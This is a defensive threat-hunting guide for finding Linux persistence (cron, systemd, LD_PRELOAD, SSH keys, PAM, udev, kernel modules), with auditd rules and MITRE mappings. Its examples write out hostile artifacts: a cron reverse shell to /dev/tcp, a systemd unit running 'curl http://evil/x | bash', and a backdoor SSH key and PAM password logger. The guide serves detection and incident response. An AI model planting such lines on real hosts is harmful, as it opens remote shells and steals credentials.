---
name: analyzing-persistence-mechanisms-in-linux
description: Scan Linux systems for persistence mechanisms including crontab/systemd entries, LD_PRELOAD injection, shell profile modifications (.bashrc, .profile), and SSH authorized_keys backdoors, then correlate findings with auditd logs into an installation timeline. Use during incident response or threat hunting to detect or confirm how an adversary maintained access to a compromised Linux host.
domain: cybersecurity
subdomain: threat-hunting
tags:
- linux-persistence
- crontab
- systemd
- ld-preload
- auditd
- threat-hunting
- incident-response
mitre_attack:
- T1037.004
- T1053.002
- T1053.003
- T1053.006
- T1098.004
- T1136.001
- T1543.002
- T1546.004
- T1546.017
- T1547.006
- T1547.013
- T1548.003
- T1556
- T1574.006
- T1014
version: '1.0'
author: mahipal
license: Apache-2.0
d3fend_techniques:
- Executable Denylisting
- Execution Isolation
- File Metadata Consistency Validation
- Process Termination
- Content Format Conversion
nist_csf:
- DE.CM-01
- DE.AE-02
- DE.AE-07
- ID.RA-05
---

# Analyzing Persistence Mechanisms in Linux

## Overview

Adversaries establish persistence on Linux systems through crontab jobs, systemd service/timer units, LD_PRELOAD library injection, shell profile modifications (.bashrc, .profile), SSH authorized_keys backdoors, and init script manipulation. This skill scans for all known persistence vectors, checks file timestamps and integrity, and correlates findings with auditd logs to build a timeline of persistence installation.


## When to Use

- When investigating security incidents that require analyzing persistence mechanisms in linux
- When building detection rules or threat hunting queries for this domain
- When SOC analysts need structured procedures for this analysis type
- When validating security monitoring coverage for related attack techniques

## Prerequisites

- Root or sudo access on target Linux system (or forensic image)
- auditd configured with file watch rules on persistence paths
- Python 3.8+ with standard library (os, subprocess, json)
- Optional: OSSEC/Wazuh agent for file integrity monitoring alerts

## Steps

1. **Scan Crontab Entries** — Enumerate all user crontabs, /etc/cron.d/, /etc/cron.daily/, and anacron jobs for suspicious commands
2. **Audit Systemd Units** — Check /etc/systemd/system/ and ~/.config/systemd/user/ for non-package-managed service and timer units
3. **Detect LD_PRELOAD Hijacking** — Check /etc/ld.so.preload and LD_PRELOAD environment variable for injected shared libraries
4. **Inspect Shell Profiles** — Scan .bashrc, .bash_profile, .profile, /etc/profile.d/ for injected commands or reverse shells
5. **Check SSH Authorized Keys** — Audit all authorized_keys files for unauthorized public keys with command restrictions
6. **Correlate Auditd Logs** — Search auditd logs for file modification events on persistence paths to build an installation timeline
7. **Generate Persistence Report** — Produce a risk-scored report of all discovered persistence mechanisms

## Expected Output

- JSON report of all persistence mechanisms found with risk scores
- Timeline of persistence installation from auditd correlation
- MITRE ATT&CK technique mapping (T1053, T1543, T1574, T1546)
- Remediation commands for each detected persistence mechanism

# Research: Linux Persistence Mechanisms — Authoritative Technical Content

## Prerequisites

- **Access**: root/sudo on live host or read-only forensic image mount. Persistence analysis is meaningless without full filesystem + `/proc` visibility; non-root runs miss per-user crontabs, system units, PAM.
- **Auditd configured** with file-watch rules on persistence paths (`-w <path> -p wa -k <key>`) AND execution watches (`-w /usr/bin/crontab -p x`, `-w /usr/bin/systemctl -p x`) before the incident window, else only filesystem forensics remain.
- **Package database** available (`dpkg -S` / `rpm -qf` / `pacman -Qo`) to distinguish distro-managed vs. attacker-dropped files — the single highest-value filter.
- **Baseline**: known-good file hashes/timestamps for `/etc`, service unit inventory, module list (`lsmod`), PAM config; without baseline, every finding is unverifiable.
- **Tools**: `ausearch`/`aureport`, `stat`, `sha256sum`, `systemctl`, `lsmod`, `modinfo`, `ldd`, `findmnt`, `journalctl`, `dpkg`/`rpm`.
- **Time sync**: verify NTP/RTC; auditd timestamps are the correlation anchor.
- **Scope awareness**: container vs. host — persistence inside a container namespace differs from host; check `/proc/1/cgroup`, `containerd`/`docker`.

## Signals

High-value indicators that a persistence artifact is attacker-placed:

- **Ownership/origin**: file not owned by any package (`dpkg -S` returns non-zero); unit not shipped by distro package.
- **Location anomalies**: payloads in `/tmp`, `/dev/shm`, `/var/tmp`, hidden dirs (`.cache/.x`), world-writable paths, or paths mimicking system binaries (`/usr/bin/.systemd`).
- **Content**: reverse-shell one-liners (`bash -i >& /dev/tcp/`, `nc -e`, `socat EXEC`), `curl|bash`, `base64 -d`, `chmod +s`, `nohup`/`disown` detach, encoded payloads.
- **Identity**: `User=root` or omitted (defaults root) in system units; new UID-0 accounts; `pam_permit.so`/`pam_exec.so` in auth stack.
- **SSH keys**: `command=` restrictions with forced commands, `no-pty` absent on restricted keys, keys added to accounts that never use SSH, keys with comment typosquatting (`root@localhost`).
- **LD_PRELOAD**: `/etc/ld.so.preload` non-empty, especially pointing into `/tmp`/`/dev/shm`; `LD_PRELOAD` in `/proc/*/environ` for long-lived daemons.
- **Systemd**: `Restart=always`, `WantedBy=multi-user.target`, `ExecStart` to interpreter one-liners, drop-ins under `*.service.d/`, generators in `/etc/systemd/system-generators/`, user units under `~/.config/systemd/user/` and `~/.local/share/systemd/user/`.
- **Timers**: `.timer` with `OnBootSec=`/`OnUnitActiveSec=` triggering a suspicious service.
- **Cron**: entries in `/etc/cron.d/` with a `user` field (vs. per-user crontab), `@reboot`, very frequent intervals, output redirected to `/dev/null`.
- **at jobs**: scripts in `/var/spool/cron/atjobs/` / `/var/spool/at/` ending in attacker commands.
- **rc/init**: `/etc/rc.local` executable, new scripts in `/etc/init.d/` + symlinks in `/etc/rc*.d/`.
- **udev**: `RUN+=`/`PROGRAM=`/`IMPORT{program}` in rules, especially matching broad device classes (fires at boot).
- **XDG autostart**: `.desktop` with `Exec=` in `~/.config/autostart/` or `/etc/xdg/autostart/`, `Hidden=false`.
- **Kernel modules**: entries in `/etc/modules`, `/etc/modules-load.d/`, `/etc/modprobe.d/` (`install`/`remove` hooks), modules loaded not in package manifest, taint flags (`/proc/sys/kernel/tainted`).
- **PAM**: `pam_exec.so` lines, modules outside `/lib/*/security/`, `pam_permit.so` as sufficient, `@include` of attacker files.
- **Polkit/NetworkManager/D-Bus**: rules in `/etc/polkit-1/rules.d/`, dispatcher scripts, system service files granting broad privileges.
- **GRUB/dracut**: modified `/etc/grub.d/`, `/etc/default/grub` (boot-time code execution).
- **Account manipulation**: new users, UID 0 duplicates, modified `/etc/passwd`/`/etc/shadow`, sudoers changes.

## Techniques

Map every finding to MITRE ATT&CK:

| Vector | Technique | ID |
|---|---|---|
| Cron | Scheduled Task/Job: Cron | T1053.003 |
| at jobs | Scheduled Task/Job: At | T1053.002 |
| systemd timers | Scheduled Task/Job: Systemd Timers | T1053.006 |
| systemd services | Create/Modify System Process: Systemd Service | T1543.002 |
| rc.local / init.d | Boot or Logon Initialization Scripts: RC Scripts | T1037.004 |
| shell profiles | Event Triggered Execution: Unix Shell Configuration Modification | T1546.004 |
| udev rules | Event Triggered Execution: Udev Rules | T1546.017 |
| LD_PRELOAD / ld.so.preload | Hijack Execution Flow: Dynamic Linker Hijacking | T1574.006 |
| LD_PRELOAD (env) | Hijack Execution Flow: LD_PRELOAD | T1574.006 |
| kernel modules | Boot or Logon Autostart Execution: Kernel Modules and Extensions | T1547.006 |
| XDG autostart | Boot or Logon Autostart Execution: XDG Autostart Entries | T1547.013 |
| SSH authorized_keys | Account Manipulation: SSH Authorized Keys | T1098.004 |
| PAM modules | Modify Authentication Process | T1556 |
| sudoers | Abuse Elevation Control Mechanism: Sudo and Sudo Caching | T1548.003 |
| new local account | Create Account: Local Account | T1136.001 |
| rootkit/module hiding | Rootkit | T1014 |

**Forensic correlation procedure**:
1. Enumerate artifact → capture path, hash, mtime/ctime/btime (birth time via `stat`, `debugfs` on ext4), owner, mode.
2. Package-ownership check → flag unmanaged.
3. Content extraction → parse ExecStart/commands/keys; match against suspicious pattern set.
4. Cross-reference auditd: `ausearch -k cron_modification -i --start <date>`; correlate `auid`/`uid`/`pid`/`comm` to the writing process and its parent.
5. Cross-reference `journalctl` for service start events; `last`/`lastlog` for session correlation; `wtmp`/`btmp`.
6. Build timeline: file birth time → first audit event → first execution → network connection (if available from Zeek/pcap).
7. Score risk (critical/high/medium/low) and produce remediation commands.

**auditd rule set (minimum)**:
```
-w /etc/crontab -p wa -k cron_modification
-w /etc/cron.d/ -p wa -k cron_modification
-w /etc/cron.daily/ -p wa -k cron_modification
-w /etc/cron.hourly/ -p wa -k cron_modification
-w /etc/cron.weekly/ -p wa -k cron_modification
-w /etc/cron.monthly/ -p wa -k cron_modification
-w /var/spool/cron/ -p wa -k cron_modification
-w /var/spool/cron/atjobs/ -p wa -k at_modification
-w /etc/systemd/system/ -p wa -k systemd_modification
-w /etc/systemd/user/ -p wa -k systemd_modification
-w /run/systemd/system/ -p wa -k systemd_modification
-w /etc/ld.so.preload -p wa -k ld_preload_modification
-w /etc/ld.so.conf -p wa -k ld_preload_modification
-w /etc/ld.so.conf.d/ -p wa -k ld_preload_modification
-w /etc/profile -p wa -k profile_modification
-w /etc/profile.d/ -p wa -k profile_modification
-w /etc/bash.bashrc -p wa -k profile_modification
-w /root/.bashrc -p wa -k profile_modification
-w /root/.profile -p wa -k profile_modification
-w /root/.ssh/ -p wa -k ssh_key_modification
-w /home/ -p wa -k ssh_key_modification
-w /etc/rc.local -p wa -k rc_local_modification
-w /etc/init.d/ -p wa -k init_modification
-w /etc/udev/rules.d/ -p wa -k udev_modification
-w /etc/pam.d/ -p wa -k pam_modification
-w /lib/security/ -p wa -k pam_modification
-w /lib64/security/ -p wa -k pam_modification
-w /etc/modules -p wa -k module_modification
-w /etc/modules-load.d/ -p wa -k module_modification
-w /etc/modprobe.d/ -p wa -k module_modification
-w /etc/sudoers -p wa -k sudoers_modification
-w /etc/sudoers.d/ -p wa -k sudoers_modification
-w /etc/passwd -p wa -k account_modification
-w /etc/shadow -p wa -k account_modification
```
Plus execution watches: `-w /usr/bin/crontab -p x -k cron_exec`, `-w /usr/bin/systemctl -p x -k systemd_exec`, `-w /usr/bin/at -p x -k at_exec`.

## Validation

- **Re-verify live**: re-read artifact content at analysis time; attackers may have cleaned up after first alert (transient persistence).
- **Hash verification**: compare against distro package manifest (`debsums`, `rpm -Va`, `pacman -Qk`); any mismatch on a persistence-relevant file = finding.
- **Timestamps**: `stat` (Modify/Change/Birth); compare ctime vs mtime (timestomping detection: mtime older than ctime or inode change newer than content change).
- **Process correlation**: `/proc/<pid>/exe`, `/proc/<pid>/cmdline`, `/proc/<pid>/environ` for running payloads; `lsof` for deleted-but-open executables.
- **Network**: check listening sockets (`ss -tulnp`), established connections, and whether payload IPs/domains resolve; correlate with firewall logs.
- **Reboot test (isolated sandbox only)**: snapshot VM, reboot, re-scan to confirm persistence survives — proves the mechanism actually fires; never on production.
- **Negative control**: scan a known-clean baseline host with the same tooling; diff output to calibrate noise.
- **Cross-tool corroboration**: run `chkrootkit`/`rkhunter` and compare; note their known FPs.
- **Auditd query validation**: `ausearch -k <key> --start <date> --end <date>` returns events; if empty, state "no audit coverage for window" not "no persistence".

## FP rules

- **Package manager activity**: files touched by `apt`/`dpkg`/`yum`/`dnf`/`pacman`/`zypper`/`apk` during updates. Exclude paths modified by a package-manager parent process; check `process.name`.
- **Config management**: Ansible/Puppet/Chef/Salt writes to managed paths — identify by source IP/automation account and documented playbooks; require change-ticket correlation.
- **Legitimate cron**: `logrotate`, `certbot`, `apt-daily`, `man-db`, `mlocate`, `fstrim`; verify via package ownership + expected schedule.
- **Legitimate systemd units**: vendor units under `/usr/lib/systemd/system/` owned by packages; user units under `~/.config/systemd/user/` for desktop apps (e.g., `pipewire`, `xdg-desktop-portal`).
- **Shell profile edits by users**: `.bashrc` modifications by interactive users; require content-based suspicious-pattern match, not mere modification.
- **SSH keys for automation**: deploy keys with `command=` restrictions for CI/backup — verify against CMDB/known service accounts before flagging.
- **Temporary files**: `/var/spool/cron/crontabs/tmp.*`, `/run/udev/rules.d/*rules.*`, `known_hosts.*` — explicitly excluded.
- **dpkg-new/dpkg-remove/SEQ extensions** — package upgrade artifacts.
- **Locale/terminfo updates** touching `/etc` indirectly — check parent process.
- **Container image layers**: files present in base image are not runtime persistence; verify via image digest.
- **Kernel modules from distro**: `lsmod` entries present in `/lib/modules/$(uname -r)/modules.dep` and package-owned are expected.

## Edge cases

- **systemd 260+ removed SysV/rc.local support**: `/etc/rc.local` and `/etc/init.d/` may exist but never execute on newer systemd; check `systemctl --version` and `systemd-rc-local-generator` presence before scoring.
- **User-level vs. system-level units**: `~/.config/systemd/user/` runs only when that user has a session; `~/.local/share/systemd/user/` also valid; user managers need `loginctl enable-linger`.
- **Drop-in overrides**: `/etc/systemd/system/<unit>.d/*.conf` can override `ExecStart` without modifying the unit file; must enumerate `*.d/` directories.
- **Generators**: `/etc/systemd/system-generators/`, `/usr/lib/systemd/system-generators/` execute at boot and can create units dynamically — often missed.
- **at job format differences**: Debian `/var/spool/cron/atjobs/` vs. RHEL `/var/spool/at/` vs. BSD `/var/at/jobs/`; at 3.1 uses here-doc format.
- **Anacron**: `/etc/anacrontab`, `/var/spool/anacron/` stamps; jobs in `/etc/cron.daily/` run via anacron on laptops.
- **PAM include chains**: `@include common-auth` etc.; attacker may inject into included file rather than service file.
- **Module path variance**: `/lib/x86_64-linux-gnu/security/` (Debian) vs. `/usr/lib64/security/` (RHEL) vs. `/usr/lib/security/`.
- **LD_PRELOAD in containers**: `/etc/ld.so.preload` may be bind-mounted; check mount namespace.
- **Rootkits hiding artifacts**: `lsmod` may be filtered; use `/proc/modules`, `/sys/module/`, and `kmod` from a trusted static binary or forensic image.
- **Encrypted/overlay filesystems**: persistence may be in lower/upper overlay layers; inspect `mount`/`overlay` mounts.
- **Immutable flag**: attacker may set `chattr +i` to prevent cleanup; check `lsattr`.
- **Timestomping**: compare inode ctime/btime; use `debugfs -R "stat <inode>"` on ext4/xfs.
- **Non-executable rc.local**: systemd requires executable bit; an attacker file that is non-executable won't fire but still signals intent.
- **Shell profile for non-interactive shells**: `.bashrc` only runs for interactive; `.bash_profile`/`.profile` for login; `/etc/profile.d/*.sh` system-wide; zsh/fish/ksh/csh variants.
- **SSH `authorized_keys` location**: `AuthorizedKeysFile` directive in `sshd_config` may point elsewhere; `AuthorizedKeysCommand` can run a program per auth (persistence vector).
- **sshd_config itself**: `ForceCommand`, `PermitTunnel`, `ChrootDirectory` can persist access; not in standard list.
- **Cron allow/deny**: `/etc/cron.allow`, `/etc/cron.deny` control who may use cron; an empty/missing cron.deny with broad access is a config issue.
- **systemd user lingering**: `loginctl show-user <u> -p Linger` indicates user units survive logout.
- **NetworkManager dispatcher**: scripts in `/etc/NetworkManager/dispatcher.d/` run on interface events (including boot).
- **D-Bus system services**: `/usr/share/dbus-1/system-services/` can auto-start services.
- **Polkit rules**: JavaScript rules in `/etc/polkit-1/rules.d/` can grant privileges.
- **GRUB**: `/etc/grub.d/40_custom` can execute arbitrary code at boot.

## Examples

**Example 1 — Cron reverse shell (T1053.003, critical)**
```
# /etc/cron.d/.systemd (hidden-ish name, unowned by package)
*/5 * * * * root bash -c 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'
```
Detection: package check fails; pattern `bash -i >&` matches; auditd shows write by uid 1001 via `vim` at 02:13 UTC.

**Example 2 — systemd service (T1543.002, high)**
```ini
# /etc/systemd/system/systemd-update.service (unmanaged)
[Unit]
Description=System Update
[Service]
ExecStart=/bin/bash -c 'curl -s http://evil/x | bash'
Restart=always
User=root
[Install]
WantedBy=multi-user.target
```
Detection: unmanaged unit; ExecStart contains curl|bash; `systemctl is-enabled` true; created 3 min after initial compromise per auditd.

**Example 3 — LD_PRELOAD (T1574.006, critical)**
```
# /etc/ld.so.preload
/tmp/.lib/x.so
```
Every dynamically linked binary loads attacker lib; `ldd /bin/ls` shows it; process environ of sshd contains LD_PRELOAD.

**Example 4 — SSH forced command (T1098.004, high)**
```
command="/bin/bash",no-pty,no-X11-forwarding ssh-rsa AAAA... attacker@kali
```
Backdoor key with forced shell; `no-pty` missing on a key that has `command=` is especially suspicious (interactive shell).

**Example 5 — PAM password logger (T1556, critical)**
```
# /etc/pam.d/common-auth (Debian) — appended line
auth optional pam_exec.so /usr/local/bin/.logpass
```
Module file `/usr/local/bin/.logpass` outside security dirs; package check fails.

**Example 6 — udev persistence (T1546.017, medium)**
```
# /etc/udev/rules.d/99-usb.rules
ACTION=="add", SUBSYSTEM=="usb", RUN+="/tmp/.udev.sh"
```
Fires on any USB add event including boot-time device enumeration.

**Example 7 — kernel module (T1547.006, critical)**
```
# /etc/modules-load.d/.conf
rootkit_mod
```
Module not in `/lib/modules/$(uname -r)/modules.dep`; `modinfo` shows no vermagic match; `/proc/sys/kernel/tainted` nonzero.

**Example 8 — XDG autostart (T1547.013, medium)**
```ini
# ~/.config/autostart/.update.desktop
[Desktop Entry]
Type=Application
Exec=/tmp/.upd
Hidden=false
X-GNOME-Autostart-enabled=true
```
Fires at graphical login; often missed on servers but relevant on workstations/jump hosts.

## Sources

- MITRE ATT&CK Enterprise Linux matrix & techniques: T1037, T1053, T1098, T1136, T1543, T1546, T1547, T1548, T1556, T1574, T1014 — https://attack.mitre.org/matrices/enterprise/linux/
- Elastic "Potential Persistence via File Modification" prebuilt rule (FIM) — path inventory & FP guidance — https://www.elastic.co/docs/reference/security/prebuilt-rules/rules/integrations/fim/persistence_suspicious_file_modifications
- Elastic Security Labs persistence primer series (primer/sequel/continuation/summit/grand-finale) — https://www.elastic.co/security-labs/primer-on-persistence-mechanisms
- linuxforensics.app persistence topic + hunting blog — https://www.linuxforensics.app/en/topics/persistence ; https://www.linuxforensics.app/en/blog/hunting-linux-persistence
- Sootmark/persistence — field-by-field parser reference for at/init/PAM/udev/XDG/modprobe artifacts — https://github.com/Sootmark/persistence
- Exhume — live Linux threat-hunting tool with persistence scoring table — https://github.com/Haind03/Exhume
- Forenza — systemd service forensic analysis — https://forenza.io/linux-systemd-service-files/
- Upb.ro CyberCloud — TH.Linux.Persistence.Hunt Velociraptor artifact mapping — https://cybercloud.upb.ro/blog/turning-dfir-into-leads-part-2/
- lancologne.de — autostart mechanisms in Linux forensics — https://lancologne.de/en/it-forensics/linux-forensics/autostart-mechanisms-in-linux-forensics/
- Auditd configuration reference (audit.rules) — https://man7.org/linux/man-pages/man7/audit.rules.7.html
- systemd unit documentation — https://www.freedesktop.org/software/systemd/man/systemd.service.html
- NIST CSF 2.0 (DE.CM, DE.AE) — https://www.nist.gov/cyberframework
- MITRE D3FEND (Executable Denylisting, File Metadata Consistency Validation) — https://d3fend.mitre.org/

